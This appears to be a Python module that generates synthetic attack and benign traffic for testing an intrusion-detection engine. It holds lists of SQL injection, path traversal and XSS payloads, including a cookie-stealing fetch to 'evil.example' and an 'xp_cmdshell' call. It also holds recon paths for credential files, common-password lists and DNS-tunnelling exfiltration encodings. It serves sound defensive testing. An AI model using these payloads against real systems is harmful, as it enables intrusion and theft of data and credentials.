# SPDX-License-Identifier: MIT
"""Attack variants and benign scenarios.

Every attack variant is a technique seen in real attacks or produced by
real tools (sqlmap, nikto, gobuster, hydra, iodine/dnscat2, ...). Variants
were NOT filtered to what the current rules can match: evasions that slip
past the engine are part of the point, and attack_variant lets the report
show recall per technique instead of hiding the misses.

Benign scenarios include "hard negatives": legitimate traffic that looks
like an attack to a naive rule (searches containing SQL words, a relative
redirect with "../", users mistyping passwords, an office NAT where many
people share one address, monitoring that pings on a schedule).
"""
import base64
import random
import string
from urllib.parse import quote, quote_plus

# --------------------------------------------------------------------------
# HTTP site model (what the test web server serves)
# --------------------------------------------------------------------------
PAGES = ["/", "/products", "/products/view", "/category/shoes", "/category/bags",
         "/about", "/contact", "/cart", "/checkout", "/blog", "/blog/post",
         "/help", "/faq", "/account", "/orders", "/search", "/login", "/signup"]
ASSETS = ["/static/app.css", "/static/app.js", "/static/vendor.js", "/static/logo.png",
          "/static/hero.jpg", "/static/fonts/inter.woff2", "/favicon.ico",
          "/static/img/p1.jpg", "/static/img/p2.jpg", "/static/img/p3.jpg"]
API = ["/api/v1/products", "/api/v1/cart", "/api/v1/orders", "/api/v1/user",
       "/api/v1/recommendations", "/api/v1/stock"]
MISSING = ["/static/img/old-banner.jpg", "/blog/2019/removed-post", "/apple-touch-icon.png",
           "/robots.txt.bak", "/static/app.min.js.map"]

BROWSER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
]
API_UAS = ["python-requests/2.32.3", "okhttp/4.12.0", "Go-http-client/1.1", "axios/1.7.7",
           "curl/8.9.1", "Java/21.0.4"]
MONITOR_UAS = ["kube-probe/1.31", "Prometheus/2.54.1", "Blackbox-Exporter/0.25.0",
               "UptimeRobot/2.0", "ELB-HealthChecker/2.0"]
CRAWLER_UAS = ["Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
               "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
               "Mozilla/5.0 (compatible; DuckDuckBot-Https/1.1; https://duckduckgo.com/duckduckbot)"]

SEARCH_TERMS = ["running shoes", "leather bag", "gift card", "red dress", "wireless earbuds",
                "return policy", "size guide", "winter jacket", "laptop sleeve", "water bottle",
                "black friday", "free shipping", "kids sneakers", "travel backpack", "sale"]
# Legitimate searches that contain SQL words or quotes (hard negatives).
SEARCH_HARD_NEGATIVES = ["credit union select savings", "union select committee minutes",
                         "o'brien jacket", "rock 'n' roll t-shirt", "kids' shoes",
                         "select union card", "1=1 sticker", "drop table lamp",
                         "men's or women's boots"]


def http_benign(rng, scenario):
    """Return a list of request dicts for one benign visit."""
    reqs = []
    if scenario == "normal_browsing":
        ua = rng.choice(BROWSER_UAS)
        for _ in range(rng.randint(1, 4)):
            reqs.append({"method": "GET", "path": rng.choice(PAGES), "ua": ua, "think": rng.uniform(0.5, 4.0)})
            for a in rng.sample(ASSETS, rng.randint(1, 4)):
                reqs.append({"method": "GET", "path": a, "ua": ua, "think": rng.uniform(0.01, 0.15)})
            if rng.random() < 0.08:
                reqs.append({"method": "GET", "path": rng.choice(MISSING), "ua": ua, "think": 0.05})
    elif scenario == "api_client":
        ua = rng.choice(API_UAS)
        for _ in range(rng.randint(1, 6)):
            p = rng.choice(API)
            if rng.random() < 0.6:
                p += f"?id={rng.randint(1, 99999)}&limit={rng.choice([10, 20, 50])}"
            reqs.append({"method": "GET", "path": p, "ua": ua, "think": rng.uniform(0.05, 1.0)})
    elif scenario == "search":
        ua = rng.choice(BROWSER_UAS)
        for _ in range(rng.randint(1, 3)):
            q = quote_plus(rng.choice(SEARCH_TERMS))
            reqs.append({"method": "GET", "path": f"/search?q={q}&page={rng.randint(1, 3)}",
                         "ua": ua, "think": rng.uniform(1.0, 5.0)})
    elif scenario == "search_sql_keywords":
        ua = rng.choice(BROWSER_UAS)
        q = quote_plus(rng.choice(SEARCH_HARD_NEGATIVES))
        reqs.append({"method": "GET", "path": f"/search?q={q}", "ua": ua, "think": 0.5})
    elif scenario == "relative_redirect":
        ua = rng.choice(BROWSER_UAS)
        nxt = rng.choice(["../account", "../orders", "../../cart"])
        reqs.append({"method": "GET", "path": f"/login?next={nxt}", "ua": ua, "think": 0.5})
    elif scenario == "login_form":
        ua = rng.choice(BROWSER_UAS)
        reqs.append({"method": "GET", "path": "/login", "ua": ua, "think": rng.uniform(2, 8)})
        user = rng.choice(USERNAMES)
        pw = account_password(user) if rng.random() < 0.85 else _password(rng)  # some typos
        body = f"username={user}&password={quote(pw)}"
        reqs.append({"method": "POST", "path": "/login", "ua": ua, "body": body, "think": 0.3})
    elif scenario == "crawler":
        ua = rng.choice(CRAWLER_UAS)
        for p in ["/robots.txt", "/sitemap.xml"] + rng.sample(PAGES, rng.randint(3, 12)):
            reqs.append({"method": "GET", "path": p, "ua": ua, "think": rng.uniform(0.5, 2.0)})
    elif scenario == "health_check":
        ua = rng.choice(MONITOR_UAS)
        reqs.append({"method": "GET", "path": rng.choice(["/healthz", "/readyz", "/", "/status"]),
                     "ua": ua, "think": 0})
    else:
        raise ValueError(scenario)
    return reqs


# Hard negatives are kept rare, as in real traffic: about 1 in 170 visits
# searches with SQL words, 1 in 500 follows a relative "../" redirect.
HTTP_BENIGN_MIX = [("normal_browsing", 55), ("api_client", 14), ("search", 11.4),
                   ("search_sql_keywords", 0.6), ("relative_redirect", 0.2),
                   ("login_form", 6), ("crawler", 4), ("health_check", 8)]

# --------------------------------------------------------------------------
# HTTP attacks
# --------------------------------------------------------------------------
ATTACK_HTTP_UAS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "curl/8.9.1",
                   "python-requests/2.32.3", "Go-http-client/1.1"]

SQLI = {
    "union_based": ["1 UNION SELECT username,password FROM users--",
                    "1 union all select null,table_name from information_schema.tables--",
                    "-1 UNION SELECT 1,@@version,3--",
                    "1' UNION SELECT NULL,NULL,NULL-- -"],
    "tautology": ["1' or 1=1--", "' or 1=1 -- -", "admin' or 1=1#", "1' or 1=1 limit 1--"],
    "boolean_blind": ["1' AND 1=1-- -", "1' AND 'a'='a", "1 AND 5432=5432",
                      "1' AND SUBSTRING(@@version,1,1)='8'-- -", "1) AND (1=1"],
    "error_based": ["1' AND extractvalue(1,concat(0x7e,version()))-- -",
                    "1' AND updatexml(1,concat(0x7e,user()),1)-- -",
                    "1 AND 1=CONVERT(int,(SELECT @@version))"],
    "time_based": ["1' AND SLEEP(5)-- -", "1; SELECT pg_sleep(5)--",
                   "1' WAITFOR DELAY '0:0:5'--", "1' AND BENCHMARK(5000000,MD5(1))-- -"],
    "stacked_queries": ["1; DROP TABLE users--", "1'; INSERT INTO log VALUES('x')--",
                        "1; EXEC xp_cmdshell('whoami')--"],
    "comment_obfuscation": ["1 UN/**/ION SEL/**/ECT 1,2,3--", "1'/**/oR/**/1=1--",
                            "1 /*!50000UNION*/ /*!50000SELECT*/ 1,2--"],
    "double_encoded": None,   # built from union_based/tautology below
    "post_body": None,        # payload sent in a POST body, not the URL
}
SQLI_PARAMS = ["id", "item", "cat", "user", "q", "order", "sort"]
SQLI_TOOL_UAS = ["sqlmap/1.8.11#stable (https://sqlmap.org)"]

TRAVERSAL = {
    "dotdot_plain": ["../../../../etc/passwd", "../../../etc/shadow", "../../../../windows/win.ini",
                     "../../app/config/database.yml"],
    "url_encoded": ["%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "%2e%2e/%2e%2e/%2e%2e/etc/hosts"],
    "double_encoded": ["%252e%252e%252f%252e%252e%252fetc%252fpasswd",
                       "..%252f..%252f..%252fetc%252fpasswd"],
    "overlong_utf8": ["%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd", "..%c0%af..%c0%afetc%c0%afpasswd"],
    "backslash": ["..\\..\\..\\windows\\win.ini", "..%5c..%5c..%5cwindows%5cwin.ini"],
    "null_byte": ["../../../../etc/passwd%00.jpg", "../../../etc/passwd%00.png"],
    "absolute_path": ["/etc/passwd", "/proc/self/environ", "C:\\windows\\win.ini"],
    "nested_dotdot": ["....//....//....//etc/passwd", "..././..././etc/passwd"],
}
TRAVERSAL_PARAMS = ["file", "page", "template", "doc", "path", "download"]

XSS = {
    "script_tag": ["<script>alert(1)</script>", "<script>fetch('//evil.example/'+document.cookie)</script>"],
    "event_handler": ["<img src=x onerror=alert(1)>", "<body onload=alert(document.domain)>",
                      "\" autofocus onfocus=alert(1) x=\""],
    "svg_payload": ["<svg/onload=alert(1)>", "<svg><animate onbegin=alert(1) attributeName=x>"],
    "javascript_uri": ["javascript:alert(document.cookie)", "jaVasCript:alert(1)"],
    "polyglot": ["jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e"],
}
XSS_PARAMS = ["q", "comment", "name", "msg", "redirect", "search"]

RECON_PATHS = ["/admin", "/admin/login", "/wp-login.php", "/wp-admin/", "/.git/config", "/.env",
               "/phpmyadmin/", "/server-status", "/backup.zip", "/backup.sql", "/config.php.bak",
               "/.aws/credentials", "/.DS_Store", "/api/swagger.json", "/actuator/env",
               "/console", "/.svn/entries", "/web.config", "/xmlrpc.php", "/cgi-bin/test.cgi",
               "/old/", "/test/", "/dev/", "/staging/", "/db/", "/uploads/", "/tmp/", "/install.php"]
RECON_UAS = {
    "gobuster": "gobuster/3.6",
    "nikto": "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)",
    "wpscan": "WPScan v3.8.27 (https://wpscan.com/wordpress-security-scanner)",
    "dirbuster": "DirBuster-1.0-RC1 (http://www.owasp.org/index.php/Category:OWASP_DirBuster_Project)",
    "nuclei": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36 Nuclei",
    "ffuf_browser_ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
}


def _wordlist(rng, n):
    words = ["admin", "backup", "old", "test", "dev", "api", "v1", "v2", "private", "secret",
             "config", "logs", "db", "data", "files", "images", "upload", "portal", "panel",
             "manage", "login", "user", "users", "account", "billing", "internal", "debug"]
    exts = ["", "", "/", ".php", ".bak", ".old", ".zip", ".txt", ".json"]
    out = list(RECON_PATHS)
    while len(out) < n:
        out.append("/" + rng.choice(words) + rng.choice(["", "_" + rng.choice(words)]) + rng.choice(exts))
    rng.shuffle(out)
    return out[:n]


def http_attack(rng, label, variant, n):
    """Return a list of n request dicts for one attack incident."""
    reqs = []
    if label == "sql_injection":
        ua = rng.choice(SQLI_TOOL_UAS + ATTACK_HTTP_UAS * 2)
        for _ in range(n):
            param = rng.choice(SQLI_PARAMS)
            page = rng.choice(["/products/view", "/search", "/category/shoes", "/api/v1/products"])
            if variant == "double_encoded":
                raw = rng.choice(SQLI["union_based"] + SQLI["tautology"])
                val = quote(quote(raw, safe=""), safe="")
                reqs.append({"method": "GET", "path": f"{page}?{param}={val}", "ua": ua})
            elif variant == "post_body":
                raw = rng.choice(SQLI["union_based"] + SQLI["tautology"] + SQLI["boolean_blind"])
                body = f"username={quote(raw, safe='')}&password=x"
                reqs.append({"method": "POST", "path": "/login", "ua": ua, "body": body})
            else:
                raw = rng.choice(SQLI[variant])
                reqs.append({"method": "GET", "path": f"{page}?{param}={quote(raw, safe='')}", "ua": ua})
    elif label == "path_traversal":
        ua = rng.choice(ATTACK_HTTP_UAS)
        for _ in range(n):
            raw = rng.choice(TRAVERSAL[variant])
            if rng.random() < 0.5:
                p = f"/{rng.choice(['download', 'view', 'static', 'files'])}?{rng.choice(TRAVERSAL_PARAMS)}={raw}"
            else:
                p = "/static/" + raw if not raw.startswith("/") else "/files" + raw
            reqs.append({"method": "GET", "path": p.replace("\\", "%5c") if "\\" in p else p, "ua": ua})
    elif label == "xss_attack":
        ua = rng.choice(ATTACK_HTTP_UAS + BROWSER_UAS[:2])
        for _ in range(n):
            raw = rng.choice(XSS[variant])
            reqs.append({"method": "GET",
                         "path": f"{rng.choice(['/search', '/blog/post', '/contact'])}?{rng.choice(XSS_PARAMS)}={quote(raw, safe='')}",
                         "ua": ua})
    elif label == "web_recon":
        ua = RECON_UAS[variant]
        for p in _wordlist(rng, n):
            reqs.append({"method": "GET", "path": p, "ua": ua})
    elif label == "http_flood":
        ua = rng.choice(BROWSER_UAS + API_UAS)
        for _ in range(n):
            p = rng.choice(["/", "/products", "/search?q=sale", "/api/v1/products"])
            if variant == "cache_busting":
                p += ("&" if "?" in p else "?") + "_=" + "".join(rng.choice(string.ascii_lowercase + string.digits) for _ in range(10))
            reqs.append({"method": "GET", "path": p, "ua": ua})
    else:
        raise ValueError(label)
    return reqs


# --------------------------------------------------------------------------
# SSH
# --------------------------------------------------------------------------
USERNAMES = ["alice", "bob", "carol", "dave", "erin", "frank", "grace", "heidi", "ivan", "judy",
             "mallory", "niaj", "olivia", "peggy", "rupert", "sybil", "trent", "victor", "walter",
             "deploy", "ci", "backup", "monitor", "analyst"]
ATTACK_USERS = ["root", "admin", "administrator", "ubuntu", "user", "test", "oracle", "postgres",
                "git", "pi", "ec2-user", "centos", "guest", "support", "ftp", "mysql", "nagios"]
COMMON_PASSWORDS = ["123456", "password", "12345678", "qwerty", "admin", "letmein", "welcome",
                    "123456789", "P@ssw0rd", "root", "toor", "changeme", "abc123", "Passw0rd!",
                    "iloveyou", "dragon", "master", "1q2w3e4r", "admin123", "test123"]


def _password(rng):
    return "".join(rng.choice(string.ascii_letters + string.digits + "!@#$%") for _ in range(rng.randint(10, 16)))


def account_password(user):
    """Deterministic 'real' password for each benign account on the test SSH
    server, so benign logins succeed and typos fail."""
    import hashlib  # stable across processes, unlike hash()
    return f"{user}-Pw-{int(hashlib.sha256(user.encode()).hexdigest()[:8], 16) % 100000:05d}"


def leaked_pairs(rng, n):
    """user:password pairs as found in combo lists: mostly emails/handles
    that don't exist here, some real usernames with wrong passwords."""
    out = []
    for _ in range(n):
        if rng.random() < 0.3:
            out.append((rng.choice(USERNAMES), rng.choice(COMMON_PASSWORDS)))
        else:
            out.append((rng.choice(["j.smith", "mike88", "sarah.k", "tom_w", "anna2020", "kevin.l",
                                    "lisa.m", "dan_r", "emma.j", "chris77"]) + str(rng.randint(1, 99)),
                        rng.choice(COMMON_PASSWORDS)))
    return out


# --------------------------------------------------------------------------
# DNS
# --------------------------------------------------------------------------
BENIGN_DOMAINS = ["www.example.com", "mail.example.com", "api.example.com", "cdn.example.net",
                  "login.example.org", "docs.example.org", "status.example.net", "updates.example.net",
                  "img.example.com", "static.example.com", "auth.example.com", "news.example.org",
                  "shop.example.com", "pay.example.net", "maps.example.org", "time.example.net",
                  "calendar.example.com", "chat.example.org", "video.example.net", "fonts.example.net"]
BENIGN_QTYPES = [(1, 60), (28, 25), (65, 6), (15, 3), (5, 2), (16, 2), (12, 2)]


def dns_benign(rng, scenario):
    """Return (qname, qtype) for one benign lookup."""
    if scenario == "normal_lookup":
        qt = _weighted(rng, BENIGN_QTYPES)
        if qt == 12:
            return f"{rng.randint(1, 254)}.{rng.randint(0, 255)}.113.203.in-addr.arpa", 12
        return rng.choice(BENIGN_DOMAINS), qt
    if scenario == "cdn_hashed_name":   # hard negative: long random-looking labels
        h = "".join(rng.choice("0123456789abcdef") for _ in range(rng.randint(16, 40)))
        return f"{h}.{rng.choice(['edge.example-cdn.net', 'cloudfront.example.net', 'akamai.example.net'])}", rng.choice([1, 28])
    if scenario == "mail_auth_txt":     # hard negative: TXT lookups by mail servers
        d = rng.choice(["example.com", "example.org", "example.net"])
        return rng.choice([d, f"_dmarc.{d}", f"selector{rng.randint(1, 2)}._domainkey.{d}"]), 16
    raise ValueError(scenario)


DNS_BENIGN_MIX = [("normal_lookup", 90), ("cdn_hashed_name", 7), ("mail_auth_txt", 3)]

TUNNEL_DOMAINS = ["t.exfil-relay.test", "c2.update-check.test", "ns.cdn-sync.test", "d.telemetry-hub.test"]


def dns_tunnel(rng, variant, seq):
    """One tunnelling query. Payload bytes are random (stand-in for the
    exfiltrated data), encoded the way the named tool family encodes them."""
    apex = TUNNEL_DOMAINS[seq % len(TUNNEL_DOMAINS)] if variant == "rotating_domains" else TUNNEL_DOMAINS[0]
    data = bytes(rng.getrandbits(8) for _ in range(rng.randint(20, 45)))
    if variant in ("txt_base32", "rotating_domains"):
        enc = base64.b32encode(data).decode().rstrip("=").lower()
        qtype = 16
    elif variant == "null_hex":
        enc = data.hex()
        qtype = 10
    elif variant == "cname_base64url":
        enc = base64.urlsafe_b64encode(data).decode().rstrip("=").replace("_", "0").replace("-", "1").lower()
        qtype = 5
    elif variant == "a_record_beacon":   # short, periodic, low volume
        enc = data[:6].hex()
        qtype = 1
    else:
        raise ValueError(variant)
    labels = [enc[i:i + 63] for i in range(0, len(enc), 63)]
    return f"{seq:x}." + ".".join(labels) + "." + apex, qtype


def _weighted(rng, pairs):
    total = sum(w for _, w in pairs)
    x = rng.uniform(0, total)
    for v, w in pairs:
        x -= w
        if x <= 0:
            return v
    return pairs[-1][0]


weighted = _weighted
